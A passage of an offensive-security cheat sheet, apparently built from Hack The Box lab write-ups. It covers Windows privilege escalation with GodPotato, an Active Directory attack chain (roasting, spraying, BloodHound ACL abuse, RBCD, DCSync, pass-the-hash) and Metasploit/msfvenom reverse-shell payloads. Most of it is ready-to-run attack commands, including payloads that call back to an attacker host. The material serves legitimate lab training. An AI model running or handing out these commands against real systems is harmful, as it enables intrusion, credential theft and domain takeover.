- Grab it on Kali from the GodPotato releases page · `-NET4` is the build for the .NET 4 that ships with modern Windows · `-cmd` runs one command as SYSTEM. Start with `whoami`, then whatever you need (a reverse shell, reading a file).
- Service accounts (`NETWORK SERVICE`, `LOCAL SERVICE`, `IIS APPPOOL\…`) have `SeImpersonatePrivilege` by default, so a shell as one of them is one step from SYSTEM.

*Seen in:* [DarkTrust](/writeups/machines/darktrust/).

**Windows privesc CVEs (cross-compile the PoC)**

```bash
x86_64-w64-mingw32-gcc poc.c -o poc.exe -municode -lole32 -loleaut32 -luuid
```

- `x86_64-w64-mingw32-gcc` builds a 64-bit Windows `.exe` from C on Kali (`sudo apt install mingw-w64`) · `-municode` for PoCs whose entry point is `wmain` · `-lole32 -loleaut32 -luuid` link the COM libraries that PoCs touching Windows services usually need.
- Find candidates from the build number (nmap's `rdp-ntlm-info` shows it, or `systeminfo` on the box) and search a PoC index for recent local privilege-escalation bugs.
- Check `whoami` the moment the callback lands. On DarkTrust, Trustfall ([CVE-2026-88235](/writeups/machines/darktrust/)) got a DLL loaded by a Windows component, but it ran as `NETWORK SERVICE`, not SYSTEM. That's why "add sarah to Administrators" failed. `SeImpersonate` + GodPotato (above) finished it.
- A PoC that plants a DLL still needs the DLL itself: build it with [msfvenom](#mf-payload-files-with-msfvenom) `-f dll`.

*Seen in:* [DarkTrust](/writeups/machines/darktrust/).

## Active Directory

> **My own coverage is thin here:** [Support](/writeups/machines/support/) is my only AD machine so far, and the [Campfire-1](/writeups/sherlocks/campfire-1/), [Campfire-2](/writeups/sherlocks/campfire-2/), [Noxious](/writeups/sherlocks/noxious/), [Reaper](/writeups/sherlocks/reaper/) and [CrownJewel-1](/writeups/sherlocks/crownjewel-1/) Sherlocks show the same attacks from the defender's side. Everything marked **(standard)** is the usual OSCP / CPTS workflow that I haven't used in a writeup yet.

The path, as a tree:

```text
no creds ──► usernames ──► AS-REP roast / password spray ──► first user
first user ──► shares, WinRM, Kerberoast, BloodHound
BloodHound ──► ACL edges ──► another user / group / computer
computer you control ──► RBCD ──► admin on that host
DCSync rights or DA ──► dump every hash ──► pass-the-hash anywhere
```

```bash
echo "$IP $DOMAIN dc.$DOMAIN" | sudo tee -a /etc/hosts
export USER=someone PASS='Passw0rd!'
```

### AD: the toolbox

Most AD work is the same dozen tools. Knowing *which one answers which question* matters more than memorising flags.

**From Linux (your attack box)**

| Tool | What it answers | Needs creds? |
| --- | --- | --- |
| `nxc` (NetExec) | Swiss-army knife: does this login work, on which hosts, with what access (SMB, LDAP, WinRM, MSSQL, RDP)? Modules add extra checks with `-M`. | no / yes |
| `enum4linux-ng` | One-shot SMB/RPC summary: domain name, users, groups, shares, password policy. | no |
| `rpcclient` | Ask the DC directly over RPC (`enumdomusers`, `querydominfo`) when null sessions are allowed. | no / yes |
| `smbmap` | Which shares can I read or write, and what is inside them (`-r` recursive)? | no / yes |
| `kerbrute` | Which usernames exist, checked via Kerberos without a login attempt. | no |
| `ldapsearch` / Apache Directory Studio | Raw LDAP: read any attribute (`description`, `info`, `memberOf`). Directory Studio is the GUI version. | yes |
| `ldapdomaindump` | Dumps users, groups, computers and policy into HTML/JSON you can grep. | yes |
| impacket suite | `GetNPUsers`, `GetUserSPNs`, `lookupsid`, `secretsdump`, `getST`, `psexec` / `wmiexec` / `smbexec`: one script per protocol trick. | mostly yes |
| `bloodhound-ce-python` | Collects the domain graph for BloodHound from Linux. | yes |
| `bloodyAD` | Turns BloodHound edges into LDAP changes (passwords, group members, rights). | yes |
| `certipy` | Finds and abuses AD Certificate Services template mistakes (ESC1–ESC16). | yes |
| `evil-winrm` | Interactive PowerShell over WinRM, with upload/download built in. | yes |
| `responder` | Answers broadcast name lookups on the LAN to capture NetNTLM hashes. | no |

**From a Windows foothold (standard)**

Upload them with `evil-winrm`'s built-in `upload` command.

| Tool | What it answers |
| --- | --- |
| `SharpHound.exe` | The BloodHound collector, run as the domain user you already are. |
| PowerView (`PowerView.ps1`) | PowerShell AD queries: `Get-DomainUser`, `Get-DomainGroup`, `Find-InterestingDomainAcl`. |
| `Rubeus.exe` | Kerberos from Windows: roasting, ticket requests, ticket inspection. |
| `mimikatz.exe` | Reads credentials and tickets out of memory once you are local admin. |
| `winPEAS.exe` | Local privesc checks, see [Privesc: Windows](#privesc-windows). |

- Defender usually eats the Windows tools on sight. On HTB that is often off; in CPTS / OSCP labs expect to need the Linux route.

### AD: enumerate the domain

**Ask:** What is the domain called? What is the password policy (lockout threshold!)? Who are the users, and does any `description` or `info` field hold a password? Which shares can I read now that I have a user?

```bash
enum4linux-ng -A $IP
rpcclient -U '' -N $IP -c 'querydominfo; enumdomusers'
nxc smb $IP -u $USER -p "$PASS" --pass-pol
nxc ldap $IP -u $USER -p "$PASS" --users
nxc ldap $IP -u $USER -p "$PASS" -M get-desc-users
nxc smb $IP -u $USER -p "$PASS" -M spider_plus
smbmap -H $IP -u $USER -p "$PASS" -r --depth 3
ldapdomaindump -u "$DOMAIN\\$USER" -p "$PASS" -o ldd/ $IP
impacket-lookupsid "$DOMAIN/$USER:$PASS@$IP"
```

- `enum4linux-ng -A` runs every check; read the **password policy** and **domain SID** lines first.
- `rpcclient -U '' -N` empty user, no password · `-c` run these commands and exit.
- `--pass-pol` lockout threshold and window: know it *before* any spray.
- `--users` lists users with their `description` · `-M get-desc-users` prints only the ones that have one (passwords hide there).
- `-M spider_plus` lists every readable file on every share into a JSON file · `smbmap -r --depth 3` does the same by hand.
- `ldapdomaindump -o ldd/` writes `domain_users.html` etc.; open it in a browser or `grep -i pass ldd/*.json`.
- `lookupsid` brute-forces RIDs to list users and groups, even when `--users` is filtered. **(standard)** for all of the above.

*Seen in:* [Support](/writeups/machines/support/) (the `support` user's password sat in its LDAP `info` attribute; I found it with Apache Directory Studio).

### AD: no credentials

**Ask:** Null or guest access? Can I build a user list? Does any account skip Kerberos pre-auth? Am I on an internal network where Responder works?

```bash
nxc smb $IP -u '' -p '' --users
nxc smb $IP -u 'guest' -p '' --rid-brute | grep SidTypeUser
kerbrute userenum -d $DOMAIN --dc $IP /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
impacket-GetNPUsers "$DOMAIN/" -usersfile users.txt -no-pass -dc-ip $IP -format hashcat -outputfile asrep.txt
nxc smb $IP -u users.txt -p 'Welcome2026!' --continue-on-success
```

- `--users` list users over SMB/RPC · `--rid-brute` walk SIDs to find accounts.
- `kerbrute userenum` checks names against Kerberos without logging in.
- `GetNPUsers` asks for AS-REPs of accounts without pre-auth · `-no-pass` you have no password · `-format hashcat` crack with mode 18200. **(standard)**
- A spray is one password across all users; check the lockout policy first with `--pass-pol` once you have any account. **(standard)**
- On an internal network, `sudo responder -I eth0` captures NetNTLMv2 hashes (mode 5600) from typo'd share names. See [Noxious](/writeups/sherlocks/noxious/).

### AD: one user

**Ask:** What can this user read? Can it log in with WinRM? Are there kerberoastable service accounts? What does BloodHound say?

```bash
nxc smb $IP -u $USER -p "$PASS" --shares
nxc winrm $IP -u $USER -p "$PASS"
evil-winrm -i $IP -u $USER -p "$PASS"
impacket-GetUserSPNs "$DOMAIN/$USER:$PASS" -dc-ip $IP -request -outputfile kerberoast.txt
bloodhound-ce-python -d $DOMAIN -u $USER -p "$PASS" -ns $IP -c All --zip
```

- `nxc winrm` prints `(Pwn3d!)` when the account may use WinRM → `evil-winrm` gives a shell.
- `GetUserSPNs -request` gets tickets for service accounts → crack with mode 13100. **(standard)**
- `bloodhound-ce-python` collects the domain graph · `-ns` DNS server (the DC) · `-c All` every collection method · `--zip` one file to upload.

*Seen in:* [Support](/writeups/machines/support/) (WinRM as `support`, then BloodHound).

### AD: BloodHound and ACLs

```bash
curl -L https://ghst.ly/getbhce -o docker-compose.yml
sudo docker compose up -d
sudo docker compose logs bloodhound | grep -i "initial password"
```

- Open `http://localhost:8080`, log in as `admin` with that password, upload the zip.
- Workflow: search your user → **Mark as owned** → open **Outbound Object Control** → right-click an edge → **Windows/Linux Abuse** tells you the commands.

| Edge on a target | What it lets you do |
| --- | --- |
| `ForceChangePassword` or `GenericAll` on a user | set their password |
| `GenericAll` or `AddMember` on a group | add yourself to it |
| `WriteDacl` on the domain | give yourself DCSync rights |
| `GenericAll` or `GenericWrite` on a computer | RBCD, see [the next section](#ad-rbcd) |

```bash
bloodyAD --host $IP -d $DOMAIN -u $USER -p "$PASS" set password target_user 'NewPass123!'
bloodyAD --host $IP -d $DOMAIN -u $USER -p "$PASS" add groupMember 'GROUP NAME' $USER
bloodyAD --host $IP -d $DOMAIN -u $USER -p "$PASS" add dcsync $USER
```

- `--host` the DC · `-d` domain · `-u` / `-p` your account. The verb (`set password`, `add groupMember`, `add dcsync`) matches the edge you have. **(standard)**

- Rights often come **through a group**: in [Support](/writeups/machines/support/), `support` was a member of a group with `GenericAll` on the DC.

### AD: RBCD

When you can write to a computer object (here the DC), make it trust a computer you control, then ask for a ticket as Administrator.

```bash
nxc ldap $IP -u $USER -p "$PASS" -M maq
impacket-addcomputer "$DOMAIN/$USER:$PASS" -computer-name 'ATTACK$' -computer-pass 'AttackPass123!' -dc-ip $IP
impacket-rbcd "$DOMAIN/$USER:$PASS" -delegate-from 'ATTACK$' -delegate-to 'DC$' -action write -dc-ip $IP
impacket-getST "$DOMAIN/ATTACK\$:AttackPass123!" -spn "cifs/dc.$DOMAIN" -impersonate Administrator -dc-ip $IP
export KRB5CCNAME="Administrator@cifs_dc.$DOMAIN@${DOMAIN^^}.ccache"
impacket-wmiexec -k -no-pass "dc.$DOMAIN"
```

- `-M maq` how many computers a normal user may add (needs to be above 0).
- `addcomputer` creates `ATTACK$` · `rbcd -action write` sets `msDS-AllowedToActOnBehalfOfOtherIdentity` on the DC to trust it.
- `getST -impersonate Administrator -spn cifs/…` gets a service ticket *as* Administrator for file/admin access to the DC.
- `KRB5CCNAME` tells impacket which ticket to use · `${DOMAIN^^}` uppercases the domain · `-k -no-pass` use Kerberos, no password.

*Seen in:* [Support](/writeups/machines/support/) (the whole chain).

### AD: dump and move

```bash
impacket-secretsdump "$DOMAIN/$USER:$PASS@$IP"
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL
evil-winrm -i $IP -u Administrator -H <NT hash>
impacket-psexec "$DOMAIN/Administrator@$IP" -hashes :<NT hash>
nxc smb 10.10.10.0/24 -u Administrator -H <NT hash>
certipy find -u "$USER@$DOMAIN" -p "$PASS" -dc-ip $IP -vulnerable -stdout
```

- `secretsdump` over the network = DCSync (needs the replication rights) · with `-ntds -system LOCAL` = offline from copied files. **(standard)**
- `-H` / `-hashes :<NT>` pass-the-hash: the NT hash works like the password.
- `nxc … -H` over a range shows every host where that hash is admin.
- `certipy find -vulnerable` checks AD Certificate Services for misconfigured templates (ESC1 and friends). **(standard)**

*Seen in:* [CrownJewel-1](/writeups/sherlocks/crownjewel-1/) (an attacker copying `ntds.dit` + `SYSTEM` via a shadow copy, from the defender side).

### AD: gotchas

- **Clock skew:** Kerberos fails if your clock is more than 5 minutes off the DC. `sudo ntpdate $IP` (or `faketime`) fixes `KRB_AP_ERR_SKEW`.
- **Names, not IPs, with Kerberos:** `-k` needs the FQDN (`dc.box.htb`) in `/etc/hosts`.
- **Quote passwords** with `!` or `$` in **single quotes**, otherwise the shell rewrites them ([Nexus](/writeups/machines/nexus/) taught me that). Machine accounts end in `$`: quote or escape them.
- **`STATUS_LOGON_FAILURE` vs `STATUS_ACCOUNT_LOCKED_OUT`:** stop spraying the moment you see lockouts.

## Metasploit Framework

### MF: Core concepts

| Term | Meaning |
|---|---|
| Exploit | Abuses a vulnerability to get code execution |
| Payload | The code that runs afterwards (e.g. a reverse shell) |
| Auxiliary | Scanners, brute-forcers, servers (no payload) |
| Post | Runs through an existing session |
| Session | An open connection to a compromised target |
| Job | A background task on your side (e.g. a listener) |
| Mixin | Shared code that module authors include |
| Plugin | Add-on for msfconsole (`load nessus`) |

### MF: Choosing a payload

Format: `OS/arch/shell/connection`, e.g. `linux/x64/meterpreter/reverse_tcp`

- **Arch:** match the target (`uname -m`: `x86_64` = x64, `i686` = x86)
- **Staged** (`meterpreter/reverse_tcp`): small stager downloads the rest; needs `multi/handler`
- **Stageless** (`meterpreter_reverse_tcp`): sent all at once; try it if staging fails

| Connection | Use when |
|---|---|
| `reverse_tcp` | Default: target connects back to you |
| `reverse_https` | Only web traffic is allowed out |
| `bind_tcp` | Target can't reach you, but you can reach it |

### MF: Payload files with msfvenom

`msfvenom` builds the same payloads as files: a program to upload, a DLL for a hijack, a web shell, or shellcode for a PoC. It attacks nothing by itself, so reach for it at any stage that needs "something that runs and calls back": foothold, lateral movement or privesc.

```bash
msfvenom -l payloads | grep windows/x64
msfvenom --list formats
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=443 -f exe -o rev.exe
msfvenom -p linux/x64/shell_reverse_tcp LHOST=$LHOST LPORT=443 -f elf -o rev.elf
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=9001 -f dll -o tzres.dll
msfvenom -p windows/x64/exec CMD='whoami > C:\Users\Public\who.txt' -f dll -o test.dll
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=$LHOST LPORT=4444 -f exe -o met.exe
msfvenom -p linux/x64/shell_reverse_tcp LHOST=$LHOST LPORT=443 -f c -b '\x00'
```

- `-p` payload (same names as [Choosing a payload](#mf-choosing-a-payload)) · `LHOST=` / `LPORT=` payload options, written without dashes · `-f` output format · `-o` output file.
- `-l payloads` / `--list formats` show what exists. Pipe through `grep`, because the lists are long.
- `exec CMD=` runs one command and doesn't call back. It's a quick way to test that your file runs at all, and as whom.
- `-b '\x00'` avoids bad bytes in shellcode (msfvenom picks an encoder to do it). With too many bad bytes it gives up, and you write the shellcode yourself, as in [Execute](/writeups/challenges/pwn/execute/).

| `-f` | Use it for |
| --- | --- |
| `exe` / `elf` | A program you upload and run (Windows / Linux) |
| `dll` | A DLL that another process loads (DLL hijack, a privesc PoC that plants one) |
| `aspx` / `php` / `war` / `jsp` | A file the web server runs, for a file-upload bug (pick its language) |
| `raw` / `c` / `python` | Shellcode to paste into an exploit or PoC |

**Catching what it sends**

- `shell_reverse_tcp` (underscore, stageless) is a plain shell: `rlwrap nc -lvnp 443` catches it.
- `shell/reverse_tcp` and anything with `meterpreter/` are staged. They need [`multi/handler`](#mf-listener-as-a-job) with the **exact same** payload, `LHOST` and `LPORT`.
- When it lands, run `whoami` (or `getuid`) first. The process that ran your file decides who you are, and on DarkTrust that was `NETWORK SERVICE`, not SYSTEM.

*Seen in:* [DarkTrust](/writeups/machines/darktrust/) (`-f dll`, `exec` and `shell_reverse_tcp`), [Execute](/writeups/challenges/pwn/execute/) (too many blacklisted bytes for msfvenom).

### MF: Before every run

```
options            # check RHOSTS, LHOST, LPORT, payload, arch
setg LHOST tun0    # set for all modules
save               # keep settings for next time
```

### MF: Initial access to privesc

```
# 1. Get in: opens session 1 (low-privileged)
use exploit/...
set RHOSTS <target>
set LHOST tun0
run
bg

# 2. Find possible privescs (only checks, doesn't exploit)
use post/multi/recon/local_exploit_suggester
set SESSION 1
run

# 3. Escalate through session 1: opens session 2
use exploit/linux/local/...
set SESSION 1      # options are per module, so set it again
set LHOST tun0
set LPORT 4445
run
```

The suggester can be wrong and misses misconfigurations, so also check `sudo -l`, SUID binaries, and LinPEAS ([Privesc: Linux](#privesc-linux)).

### MF: Listener as a job

Use when waiting for a connection, e.g. from an uploaded `msfvenom` payload.

```
use exploit/multi/handler
set payload linux/x64/meterpreter/reverse_tcp    # must match the msfvenom payload
set LHOST tun0
set LPORT 4444
set ExitOnSession false    # optional: catch multiple shells
run -j
```

### MF: Jobs and sessions

| Action | Jobs | Sessions |
|---|---|---|
| List | `jobs` | `sessions` |
| Start / open | `run -j` | `sessions -i 1` |
| Kill one | `jobs -k 0` | `sessions -k 1` |
| Kill all | `jobs -K` | `sessions -K` |

- `bg`: background the current session
- `sessions -u 1`: try to upgrade a shell to Meterpreter

### MF: Netcat or multi/handler?

- **`nc`:** plain shells and manual privesc
- **`multi/handler`:** Meterpreter, staged payloads, or using MSF modules on the shell

```bash
rlwrap nc -lvnp 4444    # best for Windows shells
nc -lvnp 4444           # best for Linux, then upgrade the TTY
```

**Linux TTY upgrade**

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
# press Enter, then:
export TERM=xterm
```

### MF: Meterpreter

| Command | Purpose |
|---|---|
| `getuid` / `sysinfo` | Current user / system info |
| `upload` / `download` | Transfer files |
| `shell` | Normal command shell |
| `portfwd` | Forward ports through the target |
| `migrate <PID>` | Move to another process |
| `getsystem` | Try admin to SYSTEM (Windows) |
| `hashdump` | Dump password hashes (needs SYSTEM/root) |

### MF: Troubleshooting

| Problem | Try |
|---|---|
| Exploit completed, but no session was created | Check `LHOST` is `tun0`, then the arch, `LPORT 443`, stageless, or `bind_tcp` |
| Handler failed to bind | Check `LHOST`; run `jobs`, then `jobs -k <id>`, or change `LPORT` |
| Session dies during staging | Use a stageless payload |

## When stuck

- Re-scan **all** TCP ports, then UDP. [Stream](/writeups/machines/stream/)
- Fuzz **vhosts**, not just directories.
- Re-read every config file and environment variable on the box.
- Check what listens on **localhost**.
- Look up the **version** of everything: web apps, services, kernel, packages, even SSH.
- Try every password you have against every user and service.
